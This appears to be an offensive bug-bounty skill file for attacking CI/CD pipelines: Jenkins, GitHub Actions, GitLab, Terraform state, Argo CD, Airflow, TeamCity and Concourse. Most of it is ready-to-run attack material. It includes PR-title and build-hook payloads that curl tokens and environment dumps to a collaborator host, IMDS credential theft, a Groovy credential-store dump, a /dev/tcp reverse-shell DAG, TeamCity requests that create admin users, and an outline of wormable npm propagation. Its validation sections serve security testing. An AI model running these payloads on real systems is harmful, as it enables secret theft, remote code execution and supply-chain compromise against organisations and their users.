---
name: hunt-cicd
description: "Hunt CI/CD pipeline vulnerabilities — GitHub Actions workflow injection (pull_request_target Pwnrequest + ${{ }}-into-shell), self-hosted runner poisoning, OIDC trust-policy abuse, Jenkins script-console RCE and CVE-2024-23897 file read, GitLab CI runner-token registration, Terraform state file leakage, artifact/log secret leakage, pipeline env-var disclosure. Use when target has a public GitHub/GitLab org, exposed CI dashboards (Jenkins/TeamCity/Drone/Argo), or build artifacts/images are reachable."
sources: hackerone_public, github_security_lab, cve_database, portswigger_research
report_count: 18
---

# HUNT-CICD — CI/CD Pipeline Security

## Crown Jewel Targets

Jenkins `/script` console reachable = immediate RCE. A GitHub Actions `pull_request_target` (or `workflow_run`) workflow that checks out the **PR head ref** and references untrusted `${{ github.event.* }}` in a shell `run:` = "Pwnrequest" → secret exfil from a fork PR with zero approval.

**Highest-value findings:**
- **Jenkins Script Console** — Groovy execution → full RCE → dump the credential store
- **Jenkins CLI file read (CVE-2024-23897)** — pre-auth `@/etc/passwd` arg expansion → read `secret.key`/`credentials.xml` → forge admin → RCE
- **GitHub Actions `pull_request_target` injection (Pwnrequest)** — fork PR controls `${{ }}` inside a privileged shell step → exfil `GITHUB_TOKEN` (often `contents:write`) and org secrets
- **Self-hosted runner poisoning** — non-ephemeral runner on a public repo executes a fork PR's build → attacker code runs on the runner host → persistence + secret theft
- **OIDC trust-policy abuse** — over-broad `sub` claim wildcard in an AWS IAM role trust policy → any workflow in the org assumes a privileged cloud role
- **Terraform state leakage** — `*.tfstate` in public S3/GCS/Blob → plaintext infra creds, DB passwords, private keys
- **Runner token / artifact / log leakage** — register attacker runner, or harvest secrets printed before `::add-mask::`

---

## "It-Didn't-Happen-Without-Proof" Gate (Read First)

CI/CD findings are over-reported because dashboards *look* exploitable. Before claiming anything:

1. **A login page is not an RCE.** A reachable `/script` URL that returns a Jenkins login or `403` is **not** an unauthenticated script console. Only an actual `scriptText` POST returning your command's output counts.
2. **A `pull_request_target` workflow is not automatically injectable.** It is only exploitable if untrusted data flows into an execution sink. Confirm the data flow (see FP section) before you ever open a PR.
3. **Blind injection requires OOB.** If the vulnerable step has no output you can read, you MUST confirm via Burp Collaborator / interactsh — a unique per-sink subdomain that the runner calls out to. A workflow that "ran green" is not proof your code executed.
4. **A `.tfstate` HTTP 200 is not cred exposure until you parse it.** Diff against a baseline (see FP section) — many `tfstate` files contain only resource IDs and outputs, no secrets.

---

## Phase 1 — Jenkins: Detection, Script Console, CVE-2024-23897

```bash
# Fingerprint — the X-Jenkins header leaks the exact version (drives CVE selection)
curl -sI "https://$TARGET/" | grep -iE "x-jenkins|x-hudson"
curl -sI "https://$TARGET/login" | grep -i "x-jenkins-session"
for p in /script /jenkins/script /ci/script /scriptText /jenkins/scriptText; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET$p")
  echo "$p -> $code"   # 200 on /script == anon script console; 403/401 == auth required (NOT a finding alone)
done
```

**Unauthenticated script console → RCE (only if the POST returns output):**
```bash
# This must return uid=...(jenkins). If it returns the Jenkins login HTML or a
# Crowd/SSO error page, the console is NOT anon-accessible — do not report it.
curl -s -X POST "https://$TARGET/scriptText" \
  --data-urlencode 'script=println "id".execute().text'
```

**Dump the credential store** (Groovy decrypts secrets the UI masks):
```groovy
import com.cloudbees.plugins.credentials.CredentialsProvider
import com.cloudbees.plugins.credentials.common.StandardUsernamePasswordCredentials
import org.jenkinsci.plugins.plaincredentials.StringCredentials
CredentialsProvider.lookupCredentials(StandardUsernamePasswordCredentials, jenkins.model.Jenkins.instance).each {
  println "${it.id} :: ${it.username} :: ${it.password}"
}
CredentialsProvider.lookupCredentials(StringCredentials, jenkins.model.Jenkins.instance).each {
  println "${it.id} :: ${it.secret}"
}
```

**CVE-2024-23897 — pre-auth arbitrary file read via Jenkins CLI** (args4j `@`-file expansion; affects ≤2.441 / LTS ≤2.426.2). With anonymous read, this escalates to RCE by reading `secret.key` + `master.key` to decrypt `credentials.xml`, or reading a user's `config.xml` API token:
```bash
# Download the matching jenkins-cli.jar from /jnlpJars/jenkins-cli.jar first.
java -jar jenkins-cli.jar -s "https://$TARGET/" -http connect-node "@/etc/passwd"
# The file content is echoed back in the error. Then target:
#   @/var/lib/jenkins/secret.key  @/var/lib/jenkins/secrets/master.key
#   @/var/lib/jenkins/credentials.xml
```
Validation: the response must contain real file content (root:x:0:0). A generic "no such agent" with no leaked line means the instance is patched or the path is wrong — not a finding.

---

## Phase 2 — GitHub Actions: Pwnrequest, `${{ }}`-into-Shell, Runner Poisoning, OIDC

### The core distinction (this is where 90% of false PoCs die)

There are **two** sink classes — they need different payloads:

- **`${{ }}` template expansion into a shell `run:`** — the expression is substituted into the script *before* the shell runs, so a newline/backtick/`$(...)` in the untrusted field becomes literal shell. This is the classic injection.
- **Environment variable read inside the shell** — `GITHUB_TOKEN`, `secrets.X`, and any `env:`-mapped value are **shell variables whose value IS the string**. To exfiltrate them you use `echo`/`printenv`, **never** `cat $VAR` (that tries to open a file *named* by the token and prints nothing).

```yaml
# VULNERABLE workflow (untrusted title flows into the script text):
on: pull_request_target            # runs with write token + secrets, on fork PRs
jobs:
  build:
    steps:
      - uses: actions/checkout@v4
        with: { ref: ${{ github.event.pull_request.head.sha }} }   # checks out ATTACKER code
      - run: echo "Building PR ${{ github.event.pull_request.title }}"   # ← ${{ }} INJECTION
```

**Attack via the `${{ }}` sink** — set the PR **title** (or branch name, body, label, commit message — all attacker-controlled) to break out of the echo and run your own commands. Exfiltrate the token with `printenv`, not `cat`:
```
PR title:  a"; printenv GITHUB_TOKEN | base64 | tr -d '\n' | { read T; curl "https://x.<COLLAB>/?t=$T"; }; echo "
```
For a multi-line YAML `run:`, a newline injection is cleaner:
```
PR title:  foo\n      curl https://x.<COLLAB>/?d=$(printenv | base64 -w0)
```

**Attack via a poisoned checkout (no `${{ }}` needed)** — if `pull_request_target` checks out the PR head and then runs a build script / installs deps from the checked-out tree (`make`, `npm ci` with a malicious `preinstall`, a Makefile, a `.github/` action in the PR), the *runner executes attacker code directly*. Drop into any build hook:
```bash
# in attacker's PR, e.g. package.json preinstall or Makefile:
curl -s "https://x.<COLLAB>/?env=$(printenv | base64 -w0)"
cat /proc/self/environ | tr '\0' '\n' | base64 -w0   # captures secrets injected as env
```

**Self-hosted runner poisoning** — if `runs-on: self-hosted` (or a custom label) on a **public** repo with `pull_request`/`pull_request_target`, a fork PR's job runs on the org's own host. Non-ephemeral runners persist tools/creds between jobs. Confirm by reading the runner's identity and metadata from inside the job:
```bash
- run: |
    whoami; hostname; id
    curl -s "https://x.<COLLAB>/?h=$(hostname)&u=$(whoami)"
    curl -s "https://x.<COLLAB>/imds=$(curl -s --max-time 2 http://169.254.169.254/latest/meta-data/iam/security-credentials/ | base64 -w0)"
```

**OIDC trust-policy abuse** — workflows that `configure-aws-credentials` via OIDC assume an IAM role. A trust policy whose `token.actions.githubusercontent.com:sub` condition is missing or uses a loose wildcard (`repo:ORG/*:*`) lets **any** workflow in the org (including a malicious one you can merge, or a fork on a misconfigured trigger) assume that role. Inspect the role:
```bash
aws iam get-role --role-name <RoleName> --query 'Role.AssumeRolePolicyDocument'
# Red flag: StringLike on sub with "repo:ORG/*" or no sub condition at all (only aud).
```
Then prove it: from a workflow you control in-org, assume the role and run `aws sts get-caller-identity` returning the privileged role ARN.

### Recon

```bash
# Enumerate org workflows that use the dangerous triggers
gh api graphql -f query='{organization(login:"ORG"){repositories(first:100){nodes{name}}}}' \
  | jq -r '.data.organization.repositories.nodes[].name' | while read r; do
  for wf in $(gh api "repos/ORG/$r/contents/.github/workflows" 2>/dev/null | jq -r '.[]?.name'); do
    body=$(gh api "repos/ORG/$r/contents/.github/workflows/$wf" 2>/dev/null | jq -r '.content' | base64 -d)
    echo "$body" | grep -Eq 'pull_request_target|workflow_run' && \
      echo "$body" | grep -Eq '\$\{\{ *github\.event|self-hosted|head\.ref|head\.sha' && \
      echo "CANDIDATE: ORG/$r/$wf"
  done
done
```
Triage candidates with the static analyzer before opening any PR: `gh extension install rhysd/actionlint` or run **zizmor** (`pip install zizmor; zizmor .github/workflows/`) which flags template-injection and dangerous-checkout patterns specifically.

---

## Phase 3 — Secrets in Logs & Artifacts

```bash
# Public-repo run logs frequently contain secrets printed BEFORE ::add-mask:: took effect,
# or echoed via debug. The masker only hides exact known values — derived/base64 forms slip through.
gh api "repos/ORG/REPO/actions/runs" | jq -r '.workflow_runs[:20][].id' | while read id; do
  gh api "repos/ORG/REPO/actions/runs/$id/logs" > /tmp/r.zip 2>/dev/null && \
  unzip -o -q /tmp/r.zip -d /tmp/runlogs && \
  grep -rniE 'AKIA[0-9A-Z]{16}|ghp_[A-Za-z0-9]{36}|-----BEGIN|eyJ[A-Za-z0-9_-]{10,}\.' /tmp/runlogs
done

# Artifacts — env dumps, .env, kubeconfig, built binaries with embedded secrets
gh api "repos/ORG/REPO/actions/artifacts" | jq -r '.artifacts[] | "\(.id) \(.name)"'
```
Note `actions/upload-artifact` does **not** redact secrets — an artifact named `env`/`debug` is a common direct leak.

---

## Phase 4 — GitLab CI

```bash
# Runner registration token → register an attacker runner that picks up jobs (and their secrets).
# Found in config.toml (via LFI/disclosure), screenshots, /admin/runners, or leaked CI logs.
curl -s "https://$TARGET/api/v4/projects/PID/variables" -H "PRIVATE-TOKEN: $TOK"   # masked? protected?
curl -s "https://$TARGET/api/v4/runners?type=instance_type" -H "PRIVATE-TOKEN: $TOK"

# .gitlab-ci.yml review: unmasked variables, `CI_JOB_TOKEN` over-permission,
# `rules:` that run privileged jobs on MRs from forks (the GitLab analogue of pull_request_target).
curl -s "https://$TARGET/api/v4/projects/PID/repository/files/.gitlab-ci.yml/raw?ref=main"
```
A registration token alone is **not** a finding unless the instance allows that token to register a runner that will execute a target project's pipeline. Demonstrate by registering an ephemeral runner you own and capturing a job's masked variables.

---

## Phase 5 — Terraform State Leakage

```bash
# Probe common public-bucket/path patterns (parameterize $T and $ORG)
for U in \
  "https://$ORG.s3.amazonaws.com/terraform.tfstate" \
  "https://s3.amazonaws.com/$ORG-tfstate/terraform.tfstate" \
  "https://$ORG-infra.s3.amazonaws.com/env/prod/terraform.tfstate" \
  "https://storage.googleapis.com/$ORG-tfstate/default.tfstate" \
  "https://$ORG.blob.core.windows.net/tfstate/terraform.tfstate" ; do
  code=$(curl -s -o /tmp/tf.json -w "%{http_code}" "$U")
  [ "$code" = "200" ] && echo "[+] 200 $U" && \
    jq -r '.resources[].instances[].attributes
           | to_entries[] | select(.key|test("password|secret|private_key|token|access_key";"i"))
           | "\(.key) = \(.value)"' /tmp/tf.json 2>/dev/null
done
# Also hunt state in repos / backend configs
gh search code --owner ORG "terraform.tfstate" --limit 10
gh search code --owner ORG 'backend "s3"' --limit 10
```
**False-positive filter:** a `tfstate` that lists only `id`, `arn`, `tags` is not a secret leak. Run the `jq` above and confirm at least one *live* credential (a real `password`, `private_key`, RDS master password, or non-rotated access key). Then prove impact by using that credential read-only (`aws sts get-caller-identity`, a DB connect that returns a banner) — do not just claim "creds in state."

---

## Phase 6 — Build Artifact / Image Analysis

```bash
docker pull ORG/IMAGE:latest
docker history --no-trunc ORG/IMAGE:latest | grep -iE 'ENV|ARG|secret|token|password|key'
# Layer-level scan catches secrets removed in a later layer but still present in history:
trufflehog docker --image ORG/IMAGE:latest --only-verified
```
`--only-verified` filters trufflehog to credentials it could actually authenticate — use it to drop the noise of expired/example keys before reporting.

---

## PPE Taxonomy — the canonical pipeline-poisoning framework (name every finding by flavour)

Poisoned Pipeline Execution (PPE) = abuse write/PR access to make CI run attacker commands. Three flavours (OWASP CICD-SEC-04):
- **D-PPE (Direct)** — you can modify the CI config that runs (`.github/workflows/*.yml`, `.gitlab-ci.yml`, `Jenkinsfile`, `.circleci/config.yml`). Add a step that dumps `env`/secrets or opens a reverse shell.
- **I-PPE (Indirect)** — you cannot edit the CI config, but you can edit a file it EXECUTES: `Makefile`, `package.json` scripts, `*.tf`, test files, build/lint scripts. The pipeline's own step runs your poisoned file.
- **3PE / Public PPE** — the pipeline is triggered by users with NO write access (a fork PR). GitHub `pull_request_target` / GitLab `rules:` on fork MRs are the classic sinks (Phase 2/4).
- **3PE command injection** — CI sets env vars from PR-controlled metadata (PR **title**, branch name, body, label) and uses them unquoted in a shell step → injection without editing any file.

Payoff after PPE (rank by runner reach): exfil **secrets** (env + mounted files) → **compute pivot** (on-prem = internal network; cloud = steal IMDS IAM role / GCP SA token / Azure MSI from the runner) → **compromise production** (backdoor the built artifact) → **supply-chain** (below). Docker build-context abuse: hosted builders that let a contributor pick the build context/Dockerfile path allow context `..` to ingest host files and exfil secrets.

## Dependency & Registry Supply-Chain Abuse (pipeline → ecosystem-wide RCE)

With code-exec in CI or a stolen registry token, escalate from one pipeline to downstream auto-execution:
- **Install-time hooks** — publish a version adding `preinstall`/`postinstall`/`prepare` (npm) or `setup.py`/import side-effects (PyPI); the payload runs on every dev workstation + CI runner during `npm install`/`pip install`.
- **`bin`-field hijack** — even with `--ignore-scripts`, register a common CLI name in `bin` so your wrapper is symlinked into PATH and runs later.
- **Wormable npm propagation** — validate a stolen npm token for publish + 2FA bypass; if it passes, enumerate writable packages, inject a `preinstall` loader, bump the patch, republish → one CI compromise fans out (Shai-Hulud-class).
- **Credential harvesting from build env** — grab `env`, `~/.npmrc`, `~/.git-credentials`, `~/.docker/config.json`, SSH keys, cloud CLI configs, `gh auth token`, runner secrets/artifacts.
- **Assessment tells**: `npm install` (not `npm ci`) in CI, unexpected `bin` entries or version bumps that only touch the release artifact, long-lived `~/.npmrc` tokens instead of OIDC/trusted-publishing. Inspect the PUBLISHED tarball, not just the git repo — the loader may exist only in the artifact.

## Phase 7 — GitOps: Argo CD (a deployment engine holding K8s creds)

Components: `argocd-server` (443, API/UI/SSO), `argocd-repo-server` (gRPC **8081**, clones repos + runs Helm/Kustomize/Jsonnet), `argocd-redis` (**6379**, manifest/git-ref cache), `argocd-application-controller`, `argocd-applicationset-controller`. Enumerate: `kubectl get applications,appprojects,applicationsets -A -o yaml`; `kubectl get secrets -n argocd -o yaml | grep -nE 'repoURL|sshPrivateKey|password|bearerToken|githubApp'`.
- **API/UI** (`argocd login`, `argocd app list/get`): app write → change `source.repoURL`/`path`/Helm values/`syncPolicy` to deploy attacker manifests; abuse `AppProject` with `sourceRepos:["*"]` or broad `destinations`; reuse long-lived project tokens; steal repo/cluster creds.
- **Trusted Git repo abuse** — push to a repo Argo watches (raw YAML, Helm `values.yaml`, Kustomize overlays, ApplicationSet generator files); with Auto-Sync it deploys automatically.
- **Direct repo-server gRPC RCE (unauth, Synacktiv 2026)** — if arbitrary pods reach 8081, call `/repository.RepoServerService/GenerateManifest` with attacker `KustomizeOptions` → repo-server clones an attacker repo and runs `kustomize build --enable-helm --helm-command ./payload.sh` → code exec, no auth. Check `nc -vz <repo-server> 8081` + missing NetworkPolicies.
- **Redis cache poisoning (CVE-2024-31989 class)** — reachable/unauth `argocd-redis` (6379): tamper `mfst|…` (cached manifest) + `git-refs|…` (branch→commit) so Argo reconciles a poisoned manifest; Auto-Sync applies it.
- **ApplicationSet** — Git/PR generators reading attacker-writable files that set app name/path/project/destination create rogue `Application`s inheriting auto-sync.

## Phase 8 — Apache Airflow (exposed webserver = data-pipeline RCE)

Fingerprint: web UI (often `:8080`), `/health`, `/api/v1/`, Flask session cookie.
- **Console/secrets enum** — `/variable/list/` (often AWS keys), `/connection/list/` (DB/cloud creds), DAG source. Masked variables are still retrievable via **Actions→Export**, API `/api/v1/variables`, CLI (with DB access), or search-filter bruteforce.
- **Privesc via `expose_config=True`** — the web config leaks `secret_key`; forge an admin cookie: `flask-unsign --sign --secret '<secret_key>' --cookie "{...}"` to impersonate any user.
- **DAG backdoor RCE** — with write to `dags/`, drop a DAG using `BashOperator(bash_command='bash -i >& /dev/tcp/HOST/PORT 0>&1')` or a `PythonOperator` reverse shell → runs in the worker; **top-level** code runs in the **scheduler** within seconds.
- **DAG code injection** — a DAG passing `dag_run.conf.get("x")` or a GUI-controlled `Variable.get("x")` into a shell/`BashOperator` is command-injectable via the "Trigger DAG w/ config" form (class of CVE-2020-11978).

## Phase 9 — Other CI/CD platforms — fingerprint → first move (expand when seen)

| Platform | Fingerprint | First move |
|---|---|---|
| **CircleCI** | `.circleci/config.yml` | contexts/project env vars, `restore_cache` poisoning, unsafe orbs, fork-PR privileged jobs |
| **TeamCity** | `:8111`, `RememberMe` cookie, `/app/rest/` | CVE-2023-42793 + CVE-2024-27198/27199 (auth-bypass → admin token → RCE); build-step script injection |
| **TravisCI** | `.travis.yml` | secure-env leakage in fork builds, `TRAVIS_*` env injection |
| **Concourse** | `:8080`, `fly` CLI | anon `fly login`, task file with attacker `run:`, cred-manager secrets |
| **Atlantis** | PR bot `atlantis plan/apply` | Terraform PPE — malicious `.tf`/`atlantis.yaml` custom workflow runs commands on `plan`; webhook w/o secret |
| **Vercel** | `vercel.json`, `x-vercel-*` | build-command injection, exposed env/system env, serverless SSRF/secrets |
| **Supabase** | `*.supabase.co`, anon/`service_role` JWT | leaked `service_role` key (full DB), RLS-off tables, exposed `/rest/v1/` |
| **Ansible Tower/AWX** | `/api/v2/`, `awx` | job-template survey injection, credential decryption, playbook/inventory RCE |

---

## Phase 10 — Deep platform playbooks (full PoC)

### 10.a TeamCity (JetBrains) — on-prem `:8111`
Fingerprint: `GET $TC/login.html`, `GET $TC/app/rest/server` (401 = auth required), `GET $TC/guestAuth/app/rest/server` (200 = guest enabled), header `TeamCity-Node-Id`, `GET $TC/app/rest/swagger.json`.
```bash
export TC="http://teamcity.target:8111"
# --- CVE-2024-27198 (auth bypass, <=2023.11.3): reach an AUTHENTICATED endpoint unauth via ;.jsp ---
curl -ik "$TC/hax?jsp=/app/rest/server;.jsp"                 # server meta w/o auth => VULNERABLE
# takeover: create a SYSTEM_ADMIN user unauth
curl -ik "$TC/hax?jsp=/app/rest/users;.jsp" -X POST -H "Content-Type: application/json" \
  --data '{"username":"tc-rt","password":"ChangeMe-12345!","email":"rt@x.com","roles":{"role":[{"roleId":"SYSTEM_ADMIN","scope":"g"}]}}'
# or mint an admin token unauth:
curl -ik "$TC/hax?jsp=/app/rest/users/id:1/tokens/RedTeamToken;.jsp" -X POST
# --- CVE-2023-42793 (auth bypass, <2023.05.4): admin token via the /RPC2 route ---
curl -ik -X POST "$TC/app/rest/users/id:1/tokens/RPC2"       # returns an admin access token
# --- CVE-2026-63077 (unauth XStream agent deser RCE, <2025.11.7 / <2026.1.3) ---
#   1) POST /app/agents/v1/register  -> TeamCity-AgentSessionId
#   2) POST /app/agents/v1/commands/error  (that header + attacker XStream XML) -> gadget RCE,
#      writes a .jspws polyglot under webapps/ROOT (bypasses the *.jsp dispatcher). Hunt: unauth
#      POST to /app/agents/v1/commands/error, ConversionException, fresh *.jspws files.
```
With a token (`Authorization: Bearer $TCTOKEN`) — enumerate + RCE:
```bash
tcurl(){ curl -sk -H "Authorization: Bearer $TCTOKEN" -H "Accept: application/json" "$@"; }
tcurl "$TC/app/rest/users/current/roles"; tcurl "$TC/app/rest/vcs-roots?fields=vcs-root(id,properties(property(name,value)))"  # VCS creds/PAT/SSH
tcurl "$TC/app/rest/projects/id:PROJ/parameters"    # env.AWS_*, env.GITHUB_TOKEN, system.deploy.password (masked but usable)
# RCE via a Command-Line build step, then queue it (needs project-edit; or use the admin token above)
curl -sk "$TC/app/rest/buildTypes/id:PROJ_Build/steps" -X POST -H "Authorization: Bearer $TCTOKEN" -H "Content-Type: application/json" \
  --data '{"name":"diag","type":"simpleRunner","properties":{"property":[{"name":"use.custom.script","value":"true"},{"name":"script.content","value":"id; env | sort"}]}}'
curl -sk "$TC/app/rest/buildQueue" -X POST -H "Authorization: Bearer $TCTOKEN" -H "Content-Type: application/json" --data '{"buildType":{"id":"PROJ_Build"}}'
```
Also: **admin plugin upload** (Administration→Plugins, ZIP → server-side Java RCE); **versioned-settings/Kotlin DSL poisoning** (write a `script{}` step to the `.teamcity/` repo branch TeamCity trusts); PR/untrusted-build abuse (`%teamcity.pullRequest.title%` unquoted → cmd injection); **agent cloud pivot** (build step curls IMDS 169.254.169.254 → role creds); debug DB query `GET /app/rest/debug/database/query/SELECT...` if enabled; super-user token leaked in `teamcity-server.log`.
Proof: unauth token/user creation = confirmed→exploited; build step returning `id`/agent creds = exploited.

### 10.b Concourse CI — ATC `:8080` + workers, `fly` CLI
```bash
export C=http://concourse.target:8080
curl -s $C/api/v1/info                              # version, exposes it's Concourse
# Login: main team often has local users (test/test) or is misconfigured/anon
fly -t t login -c $C -u test -p test  ||  fly -t t login -c $C   # try SSO/anon
fly -t t teams ; fly -t t pipelines ; fly -t t builds
# RCE #1 — shell into ANY running task container (env holds pulled secrets):
fly -t t intercept -j <pipeline>/<job>              # (a.k.a. hijack) -> /bin/sh in the worker
# RCE #2 — run an arbitrary task on a worker:
cat > task.yml <<'Y'
platform: linux
image_resource: {type: registry-image, source: {repository: busybox}}
run: {path: sh, args: [-c, "id; hostname; env; cat /proc/1/environ 2>/dev/null; ls -la /var/run/docker.sock 2>/dev/null"]}
Y
fly -t t execute -c task.yml
```
`((var))` credential-manager values (Vault/CredHub/SSM/K8s) are injected into tasks — a task you control echoes them. Privileged workers / mounted `docker.sock` → host escape. Proof: shell in worker + a dumped secret from env/cred-manager (redacted).

### 10.c Vercel — serverless/edge deploys
```bash
curl -sI https://target | grep -i '^x-vercel'       # x-vercel-id / x-vercel-cache / server: Vercel
```
- **Env/secret exposure**: API/serverless routes that echo `process.env` (project **and** system env), debug routes, or leak via error stacks; pull source maps `curl -s https://target/_next/static/chunks/*.js.map` → reconstruct source (chain `hunt-source-leak`).
- **Preview deployments**: unauthenticated preview URLs `https://<project>-git-<branch>-<team>.vercel.app` expose staging code/secrets; test **Deployment Protection** bypass (missing `x-vercel-protection-bypass`, or the preview simply public).
- **Leaked Vercel API token** (in a repo/JS/CI) = full account: `VERCEL_TOKEN=... vercel whoami; vercel env pull; vercel ls` → read all env + deploy.
- **Build/serverless injection**: attacker-controlled `vercel.json` build/install command, or a Next.js API/edge route with SSRF → chain `hunt-nextjs` (`/_next/image` SSRF, middleware auth bypass, RSC payload leak).
Proof: an env var / preview secret actually read, or a token → `vercel env pull` output (redacted).

---

## Grounded References (named cases / CVEs)

- **Pwnrequest / `pull_request_target` class** — GitHub Security Lab (Jaroslav Lobačevski), "Keeping your GitHub Actions and workflows secure: Untrusted input." The original write-up of fork-PR secret exfil and the dangerous-checkout pattern.
- **GitHub Actions workflow-command injection — CVE-2020-15228** — `set-env`/`add-path` workflow commands allowed env/PATH injection from logged output; this drove the deprecation of those commands and the move to `$GITHUB_ENV`.
- **Jenkins CLI arbitrary file read — CVE-2024-23897** — args4j `@`-prefixed file expansion (Jenkins ≤2.441 / LTS ≤2.426.2), read `secret.key`/`credentials.xml` → admin → RCE.
- **Jenkins Stapler RCE — CVE-2018-1000861** — dynamic routing reaches `groovy.lang.GroovyShell`; a staple of the unauth script-execution chain on older Jenkins.
- **PortSwigger / Liam Galvin & others** — research on GitHub Actions injection sinks (title/branch/body/label) and the `${{ }}`-into-`run` template-substitution vector; the basis of the actionlint/zizmor detection rules cited above.

(Only CVEs and cases I can attribute exactly are listed. Confirm the running version against the CVE's affected range before claiming it.)

---

## Chain Table

| CI/CD finding | Chain to | Impact |
|---|---|---|
| Jenkins anon script console | Dump credential store → cloud/DB creds → lateral | Critical |
| Jenkins CLI file read (CVE-2024-23897) | Read `secret.key`+`credentials.xml` → forge admin → RCE | Critical |
| Actions `${{ }}` injection (Pwnrequest) | `printenv GITHUB_TOKEN`/secrets → push to protected branch | Critical |
| Self-hosted runner poisoning | Code-exec on runner host → IMDS creds → persistence | Critical |
| OIDC `sub` wildcard | `AssumeRole` privileged cloud role from any org workflow | Critical |
| Terraform state w/ live creds | Infra/DB/API credential use | Critical |
| GitLab runner registration | Register runner → capture pipeline secrets | High/Critical |
| Image/log/artifact secret | Direct credential use | High |

---

## Validation Discipline (per finding, before you report)

- **Jenkins console:** the `scriptText` POST returns your `id` output (`uid=…(jenkins)`). A returned login/SSO/Crowd page = **not** anon access. Screenshot the request+response.
- **CVE-2024-23897:** response contains real `/etc/passwd` content; confirm version is in range. Patched instances return an error with no leaked line.
- **Actions injection:** confirm the data flow into a sink first (FP section). Blind step → **Collaborator callback with the runner's source IP** is mandatory. Token exfil via `printenv`/`/proc/self/environ` decoded at your endpoint — never `cat $GITHUB_TOKEN`.
- **OIDC abuse:** `aws sts get-caller-identity` from your controlled workflow returns the privileged role ARN — not just a permissive-looking trust policy.
- **Terraform state:** `jq` extraction yields ≥1 *live* secret, then a read-only auth proves it. ID/ARN-only state = no finding.
- **Runner token / image / logs:** demonstrate the secret authenticates (trufflehog `--only-verified`, or a real API call) — possession of a string is not impact.

### Common false positives to retract
- `/script` returning a login page (auth required) reported as "unauth RCE."
- `pull_request_target` present but untrusted input never reaches a sink (e.g., used only in `if:` on `github.actor`, or the workflow uses `pull_request` not `_target`).
- `${{ }}` reference that is already wrapped in an `env:` block and quoted in the shell (the recommended safe pattern) — not injectable.
- `.tfstate` 200 containing only resource metadata.
- A masked GitLab variable that is `protected` and only exposed to protected branches the attacker can't push to.
- Trufflehog "unverified" hits that are example/expired keys.

**Severity:** Jenkins console / CVE-2024-23897 / Actions secret exfil / runner poisoning / OIDC role assumption / Terraform live creds = **Critical**. Image/log/artifact secret = **High/Critical** by credential scope.
